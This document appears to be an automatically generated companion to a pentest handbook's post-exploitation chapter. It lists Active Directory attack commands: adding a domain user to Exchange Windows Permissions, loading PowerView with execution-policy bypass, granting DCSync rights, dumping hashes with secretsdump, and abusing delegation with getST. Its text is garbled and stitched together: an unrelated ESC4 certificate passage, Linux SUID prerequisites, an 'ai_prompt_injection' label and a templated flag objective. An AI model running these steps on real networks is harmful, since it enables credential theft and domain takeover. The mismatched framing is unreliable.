# Post Exploitation

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F99C8AF1CFBA3A86`
> Repository: 0xsyr0/Awesome-Cybersecurity-Handbooks
> Original path: handbooks/10_post_exploitation.md
> Source: https://github.com/0xsyr0/Awesome-Cybersecurity-Handbooks/blob/c5672bdd871a4f128abb237eaf677770874d5651/handbooks/10_post_exploitation.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `ai_prompt_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

ESC4 is when a user has write privileges over a certificate template. This can for instance be abused to overwrite the configuration of the certificate template to make the template vulnerable to ESC1. By default, Certipy will overwrite the configuration to make it vulnerable to ESC1. We can specify the -save-old parameter to save the old configuration, which is useful for restoring the configuration afterwards.

## Concept

ESC4 is when a user has write privileges over a certificate template. This can for instance be abused to overwrite the configuration of the certificate template to make the template vulnerable to ESC1. By default, Certipy will overwrite the configuration to make it vulnerable to ESC1. We can specify the -save-old parameter to save the old configuration, which is useful for restoring the configuration afterwards.

## Objective

Reproduce the documented solution for Post Exploitation and recover the flag.

## Prerequisites

- https://www.elttam.com/blog/env/#content The binary need to have the SUID bit set. A configuration mismatch between /etc/group and /etc/gshadow User is listed in /etc/gshadow but not in /etc/group Target group has no password or the attacker knows it

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Add User
- Import PowerView
- Add DCSync Rights
- DCSync

## Tools

curl, wget, netcat, socat, python, strings, file, tcpdump, hashcat, john, openssl, git, docker, smbclient, crackmapexec, impacket

## Phases

### analysis: Add User

Perform the documented Add User step.

```bash
PS C:\> net user   /add /domain
PS C:\> net group "Exchange Windows Permissions" /add
```

### analysis: Import PowerView

Perform the documented Import PowerView step.

```bash
PS C:\> powershell -ep bypass
PS C:\> . .\PowerView.ps1
```

### analysis: Add DCSync Rights

Perform the documented Add DCSync Rights step.

```bash
PS C:\> $pass = convertto-securestring '' -AsPlainText -Force
PS C:\> $cred = New-Object System.Management.Automation.PSCredential('\', $pass)
PS C:\> Add-DomainObjectAcl -Credential $cred -TargetIdentity "DC=,DC=" -PrincipalIdentity  -Rights DCSync
```

### analysis: DCSync

Perform the documented DCSync step.

```bash
impacket-secretsdump ':@'
```

### analysis: Checking File Permissions

Perform the documented Checking File Permissions step.

```bash
C:\> .\accesschk.exe /accepteula -quvw "C:\PATH\TO\FILE\.exe"
```

### analysis: Checking Service Permissions

Perform the documented Checking Service Permissions step.

```bash
C:\> .\accesschk.exe /accepteula -uwcqv  daclsvc
```

### analysis: Checking Path Permissions to find Unquoted Service Paths

Perform the documented Checking Path Permissions to find Unquoted Service Paths step.

```bash
C:\> .\accesschk.exe /accepteula -uwdq C:\
C:\> .\accesschk.exe /accepteula -uwdq "C:\Program Files\"
C:\> .\accesschk.exe /accepteula -uwdq "C:\Program Files\"
```

### analysis: Checking Registry Entries

Perform the documented Checking Registry Entries step.

```bash
C:\> .\accesschk.exe /accepteula -uvwqk
```

### analysis: General Description

ACL: Access Control List ACE: Access Control Entry DACL: Discretionary Access Control List SACL: System Access Control List

```bash
+ ACL
  - DACL
    - ACE
    - ACE
  - SACL
    - ACE
    - ACE
```

### analysis: AddAllowedToAct

Perform the documented AddAllowedToAct step.

```bash
PS C:\> Set-ADComputer -Identity  -PrincipalsAllowedToDelegateToAccount $
```

### analysis: AddAllowedToAct (command 2)

Perform the documented AddAllowedToAct step.

```bash
impacket-getST / -spn / -hashes : -impersonate 
impacket-getST /$ -spn / -hashes : -impersonate 
impacket-getST / -k -spn / -impersonate
```

### analysis: AddAllowedToAct (command 3)

Perform the documented AddAllowedToAct step.

```bash
export KRB5CCNAME=.ccache
```

## Failed Approaches / Negative Results

- Error Message Fix

## Source

- Repository: `0xsyr0/Awesome-Cybersecurity-Handbooks`
- Path: `handbooks/10_post_exploitation.md`
- Commit: `c5672bdd871a4f128abb237eaf677770874d5651`
- URL: https://github.com/0xsyr0/Awesome-Cybersecurity-Handbooks/blob/c5672bdd871a4f128abb237eaf677770874d5651/handbooks/10_post_exploitation.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
